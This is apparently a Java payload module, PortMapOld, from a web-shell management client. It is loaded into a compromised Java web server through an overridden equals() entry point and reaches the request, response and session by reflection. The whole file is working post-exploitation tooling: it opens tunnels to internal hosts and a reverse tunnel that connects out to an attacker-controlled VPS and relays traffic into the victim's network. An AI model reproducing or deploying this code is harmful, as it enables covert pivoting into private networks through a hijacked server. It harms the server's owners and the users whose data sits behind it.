package com.feishu.client.payload.java;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.lang.reflect.Method;
import java.net.InetSocketAddress;
import java.nio.ByteBuffer;
import java.nio.channels.SocketChannel;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.Map;
import java.util.Random;
import com.feishu.client.core.AppConstants;

public class PortMapOld implements Runnable {
    public static String action;
    public static String targetIP;
    public static String targetPort;
    public static String socketHash;
    public static String remoteIP;
    public static String remotePort;
    public static String extraData;
    private Object Request;
    private Object Response;
    private Object Session;
    String localKey;
    String remoteKey;
    String type;
    Object httpSession;

    /**
     * 作为入口方法接收上下文并触发结果写出。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public boolean equals(Object obj) {
        try {
            fillContext(obj);
            portMap();
            return true;
        } catch (Exception e) {
            return true;
        }
    }

    /**
     * 创建 createTunnel 相关数据或状态。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void createTunnel() throws Exception {
        String localSessionKey = "local_" + targetIP + "_" + targetPort + "_" + socketHash;
        String target = targetIP;
        int port = Integer.parseInt(targetPort);
        SocketChannel socketChannel = SocketChannel.open();
        socketChannel.connect(new InetSocketAddress(target, port));
        socketChannel.configureBlocking(false);
        sessionSetAttribute(this.Session, localSessionKey, socketChannel);
        this.Response.getClass().getMethod("setStatus", Integer.TYPE).invoke(this.Response, 200);
    }

    /**
     * 处理 portMap 业务逻辑。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public void portMap() throws Exception {
        String localSessionKey = "local_" + targetIP + "_" + targetPort + "_" + socketHash;
        if (action.equals("createLocal")) {
            try {
                String target = targetIP;
                int port = Integer.parseInt(targetPort);
                SocketChannel socketChannel = SocketChannel.open();
                socketChannel.connect(new InetSocketAddress(target, port));
                socketChannel.configureBlocking(false);
                sessionSetAttribute(this.Session, localSessionKey, socketChannel);
                this.Response.getClass().getMethod("setStatus", Integer.TYPE).invoke(this.Response, 200);
                return;
            } catch (Exception e) {
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, new byte[]{55, 33, 73, 54});
                    write.invoke(so, e.getMessage().getBytes());
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    return;
                } catch (Exception ex) {
                    ex.printStackTrace();
                    return;
                }
            }
        }
        if (action.equals("read")) {
            SocketChannel socketChannel2 = (SocketChannel) sessionGetAttribute(this.Session, localSessionKey);
            if (socketChannel2 == null) {
                return;
            }
            try {
                socketChannel2.configureBlocking(false);
                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                ByteBuffer buf = ByteBuffer.allocate(512);
                int length = socketChannel2.read(buf);
                while (length > 0) {
                    byte[] data = Arrays.copyOfRange(buf.array(), 0, length);
                    buf.clear();
                    bos.write(data);
                    length = socketChannel2.read(buf);
                }
                if (length == -1) {
                    socketChannel2.close();
                    createTunnel();
                }
                Object so2 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                so2.getClass().getMethod("write", byte[].class).invoke(so2, bos.toByteArray());
                so2.getClass().getMethod("flush", new Class[0]).invoke(so2, new Object[0]);
                so2.getClass().getMethod("close", new Class[0]).invoke(so2, new Object[0]);
                return;
            } catch (Exception e2) {
                e2.printStackTrace();
                this.Response.getClass().getMethod("setStatus", Integer.TYPE).invoke(this.Response, 200);
                try {
                    Object so3 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write2 = so3.getClass().getMethod("write", byte[].class);
                    write2.invoke(so3, new byte[]{55, 33, 73, 54});
                    write2.invoke(so3, e2.getMessage().getBytes());
                    so3.getClass().getMethod("flush", new Class[0]).invoke(so3, new Object[0]);
                    so3.getClass().getMethod("close", new Class[0]).invoke(so3, new Object[0]);
                    socketChannel2.socket().close();
                    return;
                } catch (IOException ioException) {
                    ioException.printStackTrace();
                    return;
                }
            }
        }
        if (action.equals("write")) {
            SocketChannel socketChannel3 = (SocketChannel) sessionGetAttribute(this.Session, localSessionKey);
            try {
                byte[] extraDataByte = base64decode(extraData);
                ByteBuffer buf2 = ByteBuffer.allocate(extraDataByte.length);
                buf2.clear();
                buf2.put(extraDataByte);
                buf2.flip();
                while (buf2.hasRemaining()) {
                    socketChannel3.write(buf2);
                }
                return;
            } catch (Exception e3) {
                try {
                    Object so4 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write3 = so4.getClass().getMethod("write", byte[].class);
                    write3.invoke(so4, new byte[]{55, 33, 73, 54});
                    write3.invoke(so4, e3.getMessage().getBytes());
                    so4.getClass().getMethod("flush", new Class[0]).invoke(so4, new Object[0]);
                    so4.getClass().getMethod("close", new Class[0]).invoke(so4, new Object[0]);
                    socketChannel3.socket().close();
                    return;
                } catch (IOException ioException2) {
                    ioException2.printStackTrace();
                    return;
                }
            }
        }
        if (action.equals("closeLocal")) {
            Enumeration attributeNames = sessionGetAttributeNames(this.Session);
            while (attributeNames.hasMoreElements()) {
                String attrName = attributeNames.nextElement().toString();
                if (attrName.startsWith("local_")) {
                    sessionRemoveAttribute(this.Session, attrName);
                }
            }
            return;
        }
        if (action.equals("createRemote")) {
            new Thread(new PortMapOld(this.localKey, this.remoteKey, AppConstants.ACTION_CREATE, this.Session)).start();
            this.Response.getClass().getMethod("setStatus", Integer.TYPE).invoke(this.Response, 200);
        } else if (action.equals("closeRemote")) {
            sessionSetAttribute(this.Session, "remoteRunning", false);
            Enumeration attributeNames2 = sessionGetAttributeNames(this.Session);
            while (attributeNames2.hasMoreElements()) {
                String attrName2 = attributeNames2.nextElement().toString();
                if (attrName2.startsWith("remote")) {
                    sessionRemoveAttribute(this.Session, attrName2);
                }
            }
        }
    }

    public PortMapOld(String localKey, String remoteKey, String type, Object session) {
        this.localKey = localKey;
        this.remoteKey = remoteKey;
        this.httpSession = session;
        this.type = type;
    }

    public PortMapOld() {
    }

    /**
     * 运行 run 相关数据或状态。
     *
     */
    @Override // java.lang.Runnable
    public void run() {
        if (this.type.equals(AppConstants.ACTION_CREATE)) {
            sessionSetAttribute(this.httpSession, "remoteRunning", true);
            while (((Boolean) sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                try {
                    String target = targetIP;
                    int port = Integer.parseInt(targetPort);
                    String vps = remoteIP;
                    int vpsPort = Integer.parseInt(remotePort);
                    SocketChannel remoteSocketChannel = SocketChannel.open();
                    remoteSocketChannel.connect(new InetSocketAddress(vps, vpsPort));
                    String remoteKey = "remote_remote_" + remoteSocketChannel.socket().getLocalPort() + "_" + targetIP + "_" + targetPort;
                    sessionSetAttribute(this.httpSession, remoteKey, remoteSocketChannel);
                    ByteBuffer buf = ByteBuffer.allocate(512);
                    int bytesRead = remoteSocketChannel.read(buf);
                    if (bytesRead > 0) {
                        remoteSocketChannel.configureBlocking(true);
                        SocketChannel localSocketChannel = SocketChannel.open();
                        localSocketChannel.connect(new InetSocketAddress(target, port));
                        localSocketChannel.configureBlocking(true);
                        String localKey = "remote_local_" + localSocketChannel.socket().getLocalPort() + "_" + targetIP + "_" + targetPort;
                        sessionSetAttribute(this.httpSession, localKey, localSocketChannel);
                        localSocketChannel.socket().getOutputStream().write(buf.array(), 0, bytesRead);
                        new Thread(new PortMapOld(localKey, remoteKey, "read", this.httpSession)).start();
                        new Thread(new PortMapOld(localKey, remoteKey, "write", this.httpSession)).start();
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
            return;
        }
        if (this.type.equals("read")) {
            while (((Boolean) sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                try {
                    SocketChannel localSocketChannel2 = (SocketChannel) sessionGetAttribute(this.httpSession, this.localKey);
                    SocketChannel remoteSocketChannel2 = (SocketChannel) sessionGetAttribute(this.httpSession, this.remoteKey);
                    ByteBuffer buf2 = ByteBuffer.allocate(512);
                    OutputStream so = remoteSocketChannel2.socket().getOutputStream();
                    for (int bytesRead2 = localSocketChannel2.read(buf2); bytesRead2 > 0; bytesRead2 = localSocketChannel2.read(buf2)) {
                        so.write(buf2.array(), 0, bytesRead2);
                        so.flush();
                        buf2.clear();
                    }
                    so.flush();
                    so.close();
                } catch (IOException e2) {
                    try {
                        Thread.sleep(10L);
                    } catch (Exception e3) {
                    }
                }
            }
            return;
        }
        if (this.type.equals("write")) {
            while (((Boolean) sessionGetAttribute(this.httpSession, "remoteRunning")).booleanValue()) {
                try {
                    SocketChannel localSocketChannel3 = (SocketChannel) sessionGetAttribute(this.httpSession, this.localKey);
                    SocketChannel remoteSocketChannel3 = (SocketChannel) sessionGetAttribute(this.httpSession, this.remoteKey);
                    ByteBuffer buf3 = ByteBuffer.allocate(512);
                    OutputStream so2 = localSocketChannel3.socket().getOutputStream();
                    for (int bytesRead3 = remoteSocketChannel3.read(buf3); bytesRead3 > 0; bytesRead3 = remoteSocketChannel3.read(buf3)) {
                        so2.write(buf3.array(), 0, bytesRead3);
                        so2.flush();
                        buf3.clear();
                    }
                    so2.flush();
                    so2.close();
                } catch (IOException e4) {
                    try {
                        Thread.sleep(10L);
                    } catch (Exception e5) {
                    }
                }
            }
        }
    }

    /**
     * 处理 base64decode 业务逻辑。
     *
     * @param text text 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] base64decode(String text) throws Exception {
        String version = System.getProperty("java.version");
        byte[] result = null;
        try {
            if (version.compareTo("1.9") >= 0) {
                getClass();
                Class<?> cls = Class.forName("java.util.Base64");
                Object Decoder = cls.getMethod("getDecoder", null).invoke(cls, null);
                result = (byte[]) Decoder.getClass().getMethod("decode", String.class).invoke(Decoder, text);
            } else {
                getClass();
                Object Decoder2 = Class.forName("sun.misc.BASE64Decoder").newInstance();
                result = (byte[]) Decoder2.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder2, text);
            }
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 填充 fillContext 相关数据或状态。
     *
     * @param obj obj 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map<String, Object> objMap = (Map) obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    /**
     * 处理 sessionGetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @return 处理后的结果数据
     */
    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionSetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @param value value 参数
     */
    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception e) {
        }
    }

    /**
     * 处理 sessionGetAttributeNames 业务逻辑。
     *
     * @param session session 参数
     * @return 处理后的结果数据
     */
    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration) session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionRemoveAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     */
    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception e) {
        }
    }

    /**
     * 处理 doOutPut 业务逻辑。
     *
     * @param response response 参数
     * @param data data 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void doOutPut(Object response, byte[] data) throws Exception {
        Object so = response.getClass().getMethod("getOutputStream", new Class[0]).invoke(response, new Object[0]);
        Method write = so.getClass().getMethod("write", byte[].class);
        write.invoke(so, data);
        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
    }

    /**
     * 获取 getMagic 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; i++) {
            buf[i] = (byte) random.nextInt(256);
        }
        return buf;
    }
}
